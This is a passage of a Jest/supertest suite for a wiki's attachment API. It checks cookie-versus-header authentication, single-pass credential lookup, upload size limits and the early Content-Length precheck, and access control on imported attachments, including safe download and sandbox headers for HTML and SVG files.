      const res = await request(app).get(`/api/attachments/${id}/original`).set(cookieHeaders(accessToken)).buffer(true).parse(bufferParser);
      expect(res.status).toBe(200);
      expect((res.body as Buffer).equals(pngBuffer)).toBe(true);
    });

    it('HEAD /api/attachments/:id/original succeeds with a headerless cookie', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}cookie-original-head`, '# c4');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      const res = await request(app).head(`/api/attachments/${id}/original`).set(cookieHeaders(accessToken));
      expect(res.status).toBe(200);
    });

    it('GET /api/attachments/by-key/:key succeeds with a headerless cookie', async () => {
      const driver = crowi.getPlugins().active.storage;
      if (!driver) throw new Error('storage driver missing in test env');
      const key = `user/${new Types.ObjectId().toString()}.png`;
      await driver.put(key, pngBuffer, { contentType: 'image/png' });
      try {
        const res = await request(app)
          .get(`/api/attachments/by-key/${encodeURIComponent(key)}`)
          .set(cookieHeaders(accessToken))
          .buffer(true)
          .parse(bufferParser);
        expect(res.status).toBe(200);
        expect((res.body as Buffer).equals(pngBuffer)).toBe(true);
      } finally {
        await driver.delete(key).catch(() => {});
      }
    });

    it('HEAD /api/attachments/by-key/:key succeeds with a headerless cookie', async () => {
      const driver = crowi.getPlugins().active.storage;
      if (!driver) throw new Error('storage driver missing in test env');
      const key = `user/${new Types.ObjectId().toString()}.png`;
      await driver.put(key, pngBuffer, { contentType: 'image/png' });
      try {
        const res = await request(app)
          .head(`/api/attachments/by-key/${encodeURIComponent(key)}`)
          .set(cookieHeaders(accessToken));
        expect(res.status).toBe(200);
      } finally {
        await driver.delete(key).catch(() => {});
      }
    });

    it('GET /files/:id redirects to /api/attachments/:id, and the redirect target still accepts a headerless cookie', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}cookie-files-redirect`, '# c5');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      const redirect = await request(app).get(`/files/${id}`);
      expect(redirect.status).toBe(302);
      expect(redirect.headers.location).toBe(`/api/attachments/${id}`);

      const delivered = await request(app).get(redirect.headers.location).set(cookieHeaders(accessToken)).buffer(true).parse(bufferParser);
      expect(delivered.status).toBe(200);
      expect((delivered.body as Buffer).equals(pngBuffer)).toBe(true);
    });

    it('non-delivery /attachments/* routes stay header-only: upload, meta, delete, add all 401 on a headerless cookie', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}cookie-non-delivery`, '# c6');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      const addRes = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(cookieHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel2.png', contentType: 'image/png' });
      expect(addRes.status).toBe(401);

      const uploadRes = await request(app)
        .post('/api/attachments/upload')
        .set(cookieHeaders(accessToken))
        .field('pageId', page._id)
        .field('intent', 'paste')
        .attach('file', pngBuffer, { filename: 'pixel3.png', contentType: 'image/png' });
      expect(uploadRes.status).toBe(401);

      const metaRes = await request(app).get(`/api/attachments/${id}/meta`).set(cookieHeaders(accessToken));
      expect(metaRes.status).toBe(401);

      const deleteRes = await request(app).delete(`/api/attachments/${id}`).set(cookieHeaders(accessToken));
      expect(deleteRes.status).toBe(401);

      // The upload-policy route is programmatic-client only (CLI/curl/MCP),
      // so it must NOT be added to the cookie-fallback allowlist either.
      const policyRes = await request(app).get('/api/attachments/upload-policy').set(cookieHeaders(accessToken));
      expect(policyRes.status).toBe(401);
    });

    it('a malformed Authorization header on a delivery route is rejected even with a valid cookie present', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}cookie-malformed-header`, '# c7');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      const res = await request(app).get(`/api/attachments/${id}`).set('Authorization', 'garbage').set(cookieHeaders(accessToken));
      expect(res.status).toBe(401);
    });

    /**
     * NEEDS_WORK round 2 — the broad `/attachments/*` wildcard
     * (`handlers/attachment.ts`) and the by-id literal mount
     * (`handlers/attachment-stream.ts`) both match `GET /attachments/:id`.
     * Before the fix, `attachment-stream.ts` ALSO installed
     * `createAttachmentAuth` on that literal path, so a single incoming
     * request ran credential resolution TWICE (double PAT lookup, double
     * `User.findById`, double `touchLastUsed()`). Assert exactly one
     * `PersonalAccessToken.findActiveByHash` call per request.
     */
    it('runs credential resolution exactly once per request (no double auth across the broad wildcard + by-id literal mount)', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}cookie-single-pass`, '# c8');
      const upload = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });
      expect(upload.status).toBe(200);
      const id = upload.body.attachment._id;

      const PersonalAccessToken = crowi.model('PersonalAccessToken');
      const { token, tokenHash } = PersonalAccessToken.generateToken();
      await PersonalAccessToken.create({ tokenHash, userId, name: 'attachment-single-pass-pat', scopes: ['attachments:read'] });

      const spy = jest.spyOn(PersonalAccessToken, 'findActiveByHash');
      try {
        const res = await request(app).get(`/api/attachments/${id}`).set('Authorization', `Bearer ${token}`);
        expect(res.status).toBe(200);
        expect(spy).toHaveBeenCalledTimes(1);
      } finally {
        spy.mockRestore();
      }
    });
  });

  describe('GET /api/attachments/upload-policy', () => {
    it('returns 401 without auth', async () => {
      const res = await request(app).get('/api/attachments/upload-policy');
      expect(res.status).toBe(401);
      expect(res.body.error.code).toBe('AUTHENTICATION_REQUIRED');
    });

    it('AC-1/AC-5: publishes the policy derived from the existing upload constants, with a single maxBytes.attachment (no paste/dnd)', async () => {
      const res = await request(app).get('/api/attachments/upload-policy').set(authHeaders(accessToken));

      expect(res.status).toBe(200);
      expect(res.body.allowedMimeTypes).toEqual(UPLOAD_ALLOWED_MIME);
      expect(res.body.extensionHints).toEqual(UPLOAD_EXT_TO_MIME);
      expect(res.body.maxBytes).toEqual({ attachment: UPLOAD_MAX_BYTES_DEFAULT });
      expect(res.body.profilePicture).toEqual({
        allowedMimeTypes: PROFILE_PICTURE_ALLOWED_MIME,
        maxBytes: PROFILE_PICTURE_MAX_BYTES,
      });
    });
  });

  describe('unified attachment size limit', () => {
    it('AC-13: profile picture limits are unchanged', () => {
      expect(PROFILE_PICTURE_MAX_BYTES).toBe(5 * 1024 * 1024);
    });

    it('AC-1: POST /pages/:pageId/attachments (add) accepts a file exactly at the 50 MB limit — real multipart framing pushes Content-Length past the raw limit, and the precheck must not reject that', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}add-exact-limit`, '# add');
      const exact = Buffer.alloc(UPLOAD_MAX_BYTES_DEFAULT, 0);

      const res = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', exact, { filename: 'exact.bin', contentType: 'application/octet-stream' });

      expect(res.status).toBe(200);
    });

    it('AC-1: POST /pages/:pageId/attachments (add) rejects a 1-byte-over-limit upload with 413 (post-parse check catches what the precheck framing allowance lets through)', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}add-too-large`, '# add');
      const oversize = Buffer.alloc(UPLOAD_MAX_BYTES_DEFAULT + 1, 0);

      const res = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', oversize, { filename: 'huge.bin', contentType: 'application/octet-stream' });

      expect(res.status).toBe(413);
      expect(res.body.error.code).toBe('FILE_TOO_LARGE');
    });

    it('a disallowed type that is also over the limit is answered 413: size is judged first', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}add-too-large-bad-mime`, '# add');

      const res = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', Buffer.alloc(UPLOAD_MAX_BYTES_DEFAULT + 1, 0), { filename: 'huge.exe', contentType: 'application/x-msdownload' });

      expect(res.status).toBe(413);
      expect(res.body.error.code).toBe('FILE_TOO_LARGE');
    });

    it('AC-1/AC-7: the Content-Length precheck runs BEFORE the body is read — the server 413s while only a fraction of the declared body has been sent, proving parseBody()/arrayBuffer() was never invoked', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}add-precheck-no-buffer`, '# add');

      const address = app.address();
      if (address === null || typeof address === 'string') {
        throw new Error('test server is not listening on a TCP port');
      }

      const boundary = 'crowiTestBoundaryNoBuffer';
      const multipartHead = Buffer.from(
        `--${boundary}\r\nContent-Disposition: form-data; name="file"; filename="huge.bin"\r\nContent-Type: application/octet-stream\r\n\r\n`,
      );
      // The declared Content-Length is far larger than what is ever actually
      // written below. If the handler read the body (directly, or via
      // `.openapi()`'s generated multipart validator) BEFORE checking
      // Content-Length, this request would hang waiting for the remaining
      // declared bytes instead of getting a fast 413 — that hang is exactly
      // what this test would time out on if the precheck regressed back into
      // the handler. 1 MiB comfortably clears the precheck's small
      // multipart-framing allowance (so this exercises the precheck, not the
      // post-parse check the previous test already covers).
      const declaredLength = UPLOAD_MAX_BYTES_DEFAULT + 1024 * 1024;

      const response = await new Promise<{ status: number; body: string }>((resolve, reject) => {
        const req = http.request(
          {
            host: '127.0.0.1',
            port: address.port,
            path: `/api/pages/${page._id}/attachments`,
            method: 'POST',
            headers: {
              Authorization: `Bearer ${accessToken}`,
              'Content-Type': `multipart/form-data; boundary=${boundary}`,
              'Content-Length': declaredLength,
            },
          },
          (res) => {
            const chunks: Buffer[] = [];
            res.on('data', (chunk: Buffer) => chunks.push(chunk));
            res.on('end', () => {
              resolve({ status: res.statusCode ?? 0, body: Buffer.concat(chunks).toString('utf8') });
            });
            res.on('error', reject);
          },
        );
        req.on('error', (err) => {
          // The server responding early (413) and closing the connection
          // before this end ever calls `req.end()` can surface as either a
          // reset (ECONNRESET) or a failed write to the now-closed socket
          // (EPIPE) depending on exactly when the close lands relative to
          // `req.write()` — both are the expected side effect of the fast
          // rejection this test asserts, not a failure. Only reject if we
          // have not already resolved via a full response.
          const code = (err as NodeJS.ErrnoException).code;
          if (code !== 'ECONNRESET' && code !== 'EPIPE') reject(err);
        });
        req.write(multipartHead);
        // Deliberately never call `req.end()` — only `multipartHead.length`
        // bytes (far short of `declaredLength`) are ever sent.
      });

      expect(response.status).toBe(413);
      expect(JSON.parse(response.body)).toEqual({
        error: { code: 'FILE_TOO_LARGE', message: expect.stringContaining(String(UPLOAD_MAX_BYTES_DEFAULT)) },
      });
    });

    it('AC-1/AC-7: a request with NO Content-Length header (chunked transfer) is rejected by the precheck itself, not merely by the post-parse check', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}add-chunked-too-large`, '# add');

      // The precheck rejects on the ABSENCE of `Content-Length` alone — it
      // never reads the body — so a small stream proves the same thing a
      // huge one would, without racing the server's early 413 against a
      // still-streaming multi-megabyte client write (which flakes with
      // EPIPE/ECONNRESET on some platforms).
      const res = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', unsizedStream(1024), { filename: 'small.bin', contentType: 'application/octet-stream' });

      expect(res.status).toBe(413);
      expect(res.body.error.code).toBe('FILE_TOO_LARGE');
    });

    it('AC-7: a file just over the limit but within the multipart-framing allowance passes the precheck, then the post-parse check still rejects it', async () => {
      const page = await createPageViaApi(accessToken, `${PATH_PREFIX}add-post-parse-too-large`, '# add');

      const res = await request(app)
        .post(`/api/pages/${page._id}/attachments`)
        .set(authHeaders(accessToken))
        .attach('file', Buffer.alloc(UPLOAD_MAX_BYTES_DEFAULT + 1024, 0), { filename: 'just-over.bin', contentType: 'application/octet-stream' });

      expect(res.status).toBe(413);
      expect(res.body.error.code).toBe('FILE_TOO_LARGE');
    });
  });

  describe('attachments stored by a data import, around the publication of their page', () => {
    let bundleDir: string;
    beforeAll(() => {
      bundleDir = fs.mkdtempSync(path.join(os.tmpdir(), 'import-delivery-bundle-'));
    });
    afterAll(() => fs.rmSync(bundleDir, { recursive: true, force: true }));

    /** Store one attachment through the import's own writer, for a page id that may not exist yet. */
    const importAttachment = async (pageId: string, fileName: string, effectiveMime: string, bytes: Buffer): Promise<AttachmentPlan> => {
      const entry = testAttachmentEntry(bytes, { pageId, authorId: userId, fileName, originalName: fileName, effectiveMime });
      writeTestBlob(bundleDir, bytes);
      const run = new TestImportRun(crowi, undefined, { bundle: testBundle(bundleDir, [entry]), tmpDir: crowi.tmpDir });
      await expect(run.run(run.attachment(entry))).resolves.toEqual({ kind: 'applied', targetId: entry.attachmentId });
      return entry;
    };

    const get = (url: string, token: string) => request(app).get(url).set(authHeaders(token)).buffer(true).parse(bufferParser);
    const json = (url: string, token: string) => request(app).get(url).set(authHeaders(token));

    async function expectUnreadable(entry: AttachmentPlan, token: string): Promise<void> {
      for (const suffix of ['', '/original']) {
        const res = await get(`/api/attachments/${entry.attachmentId}${suffix}`, token);
        expect(res.status).toBe(200);
        expect((res.body as Buffer).equals(fileNotFoundImage)).toBe(true);
        expect(res.headers['content-disposition']).toBeUndefined();
      }
      const download = await json(`/api/attachments/${entry.attachmentId}/download`, token);
      expect(download.status).toBe(404);
      expect(download.body.error.code).toBe('ATTACHMENT_NOT_FOUND');
      const meta = await json(`/api/attachments/${entry.attachmentId}/meta`, token);
      expect(meta.status).toBe(404);
      expect(meta.body.error.code).toBe('ATTACHMENT_NOT_FOUND');
      const list = await json(`/api/pages/${entry.pageId}/attachments`, token);
      expect(list.status).toBe(404);
      expect(list.body.error.code).toBe('PAGE_NOT_FOUND');
      const byKey = await json(`/api/attachments/by-key/${encodeURIComponent(entry.blobKey)}`, token);
      expect(byKey.status).toBe(403);
    }

    it('nobody reads them before the page exists, and only its readers afterwards', async () => {
      // A page that only its owner may read is made and set aside, so that the import runs against an id with no page yet.
      const { _id } = await createPageViaApi(accessToken, `${PATH_PREFIX}imported`, '# imported', 4 /* GRANT_OWNER */);
      const pageRow = await collectionOf('pages').findOne({ _id: new Types.ObjectId(_id) });
      if (!pageRow) throw new Error('seeded page not found');
      await collectionOf('pages').deleteOne({ _id: pageRow._id });

      const image = await importAttachment(_id, 'picture.png', 'image/png', pngBuffer);
      const html = await importAttachment(_id, 'page.html', 'text/html', Buffer.from('<script>1</script>'));
      const svg = await importAttachment(_id, 'drawing.svg', 'image/svg+xml', Buffer.from('<svg xmlns="http://www.w3.org/2000/svg"/>'));
      for (const token of [accessToken, otherAccessToken, adminAccessToken]) {
        for (const entry of [image, html, svg]) await expectUnreadable(entry, token);
      }

      await collectionOf('pages').insertOne(pageRow);

      for (const token of [otherAccessToken, adminAccessToken]) {
        for (const entry of [image, html, svg]) await expectUnreadable(entry, token);
      }
      for (const suffix of ['', '/original']) {
        const res = await get(`/api/attachments/${image.attachmentId}${suffix}`, accessToken);
        expect(res.status).toBe(200);
        expect((res.body as Buffer).equals(pngBuffer)).toBe(true);
      }
      const download = await get(`/api/attachments/${image.attachmentId}/download`, accessToken);
      expect(download.status).toBe(200);
      expect((download.body as Buffer).equals(pngBuffer)).toBe(true);
      const meta = await json(`/api/attachments/${image.attachmentId}/meta`, accessToken);
      expect(meta.status).toBe(200);
      const list = await json(`/api/pages/${_id}/attachments`, accessToken);
      expect(list.status).toBe(200);
      expect(list.body.attachments.map((a: { _id: string }) => a._id).sort()).toEqual([image, html, svg].map((entry) => entry.attachmentId).sort());
      const byKey = await json(`/api/attachments/by-key/${encodeURIComponent(image.blobKey)}`, accessToken);
      expect(byKey.status).toBe(403);

      const served = await get(`/api/attachments/${html.attachmentId}`, accessToken);
      expect(served.headers['content-type']).toBe('application/octet-stream');
      expect(served.headers['content-disposition']).toMatch(/^attachment;/);
      const drawing = await get(`/api/attachments/${svg.attachmentId}`, accessToken);
      expect(drawing.headers['content-type']).toBe('image/svg+xml');
      expect(drawing.headers['content-security-policy']).toBe('sandbox');
    });
  });
});

describe('Routes /api attachments — levels and reachable Revisions (RFC-0026 mutation leaf)', () => {
  const PATH_PREFIX = '/hono-attachment-levels/';
  const pngBuffer = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNkAAIAAAoAAv/lxKUAAAAASUVORK5CYII=', 'base64');
  let ownerToken: string;
  let otherToken: string;

  beforeAll(async () => {
    ownerToken = (await createTestUser({ name: 'Attach Levels Owner', username: 'attachLevelsOwner', email: 'attach-levels-owner@example.com' })).accessToken;
    otherToken = (await createTestUser({ name: 'Attach Levels Other', username: 'attachLevelsOther', email: 'attach-levels-other@example.com' })).accessToken;
  });

  afterEach(() => cleanupPathPrefix(PATH_PREFIX));

  const upload = (token: string, pageId: string) =>
    request(app)
      .post(`/api/pages/${pageId}/attachments`)
      .set(authHeaders(token))
      .attach('file', pngBuffer, { filename: 'pixel.png', contentType: 'image/png' });

  describe('M-6 の blob操作前edit、R-B/C の latest/usage、orphanをmetadata/listから除外', () => {
    it('decides edit before touching the blob store, reads the latest body by the pointer and keeps orphan staged Revisions out of usage', async () => {
      const Attachment = crowi.model('Attachment');
      const Revision = crowi.model('Revision');
      const Page = crowi.model('Page');
      const privatePage = await createPageViaApi(ownerToken, `${PATH_PREFIX}private`, '# p', 4);
      // No edit: refused before any upload reaches the store, and no Attachment row appears.
      const driver = crowi.getPlugins().active.storage;
      const storeWrites = jest.spyOn(driver, 'put');
      const storeDeletes = jest.spyOn(driver, 'delete');
      const refused = await upload(otherToken, privatePage._id);
      expect([403, 404]).toContain(refused.status);
      expect(await Attachment.countDocuments({ page: new Types.ObjectId(privatePage._id) })).toBe(0);
      expect(storeWrites).not.toHaveBeenCalled();
      // The owner's upload works; another user cannot remove it.
      const uploaded = await upload(ownerToken, privatePage._id);
      expect(uploaded.status).toBe(200);
      const attachmentId = uploaded.body.attachment._id as string;
      storeDeletes.mockClear();
      expect([403, 404]).toContain((await request(app).delete(`/api/attachments/${attachmentId}`).set(authHeaders(otherToken))).status);
      expect(await Attachment.countDocuments({ _id: new Types.ObjectId(attachmentId) })).toBe(1);
      expect(storeDeletes).not.toHaveBeenCalled();
      jest.restoreAllMocks();

      // R-B: the latest body is the Page pointer's; R-C: an orphan staged Revision that references the file is not usage.
      const page = await Page.findById(privatePage._id);
      await Revision.updateOne({ _id: page?.revision }, { $set: { body: `![p](/api/attachments/${attachmentId})` } });
      const orphan = new Types.ObjectId();
      await Revision.collection.insertOne({
        _id: orphan,
        page: page?._id,
        path: page?.path,
        body: `![p](/api/attachments/${attachmentId})`,
        createdAt: new Date(Date.now() + 60_000),
        authorizationStage: { id: new Types.ObjectId(), pageId: page?._id, accessVectorDigest: 'd' },
      });
      const list = await request(app).get(`/api/pages/${privatePage._id}/attachments`).set(authHeaders(ownerToken));
      expect(list.status).toBe(200);
      expect(list.body.attachments.find((entry: { _id: string }) => entry._id === attachmentId)?.inUse).toBe(true);
      const usage = await request(app).get(`/api/pages/${privatePage._id}/attachments/usage`).set(authHeaders(ownerToken));
      expect(usage.status).toBe(200);
      const referencing = JSON.stringify(usage.body);
      expect(referencing).not.toContain(String(orphan));
    });
  });
});
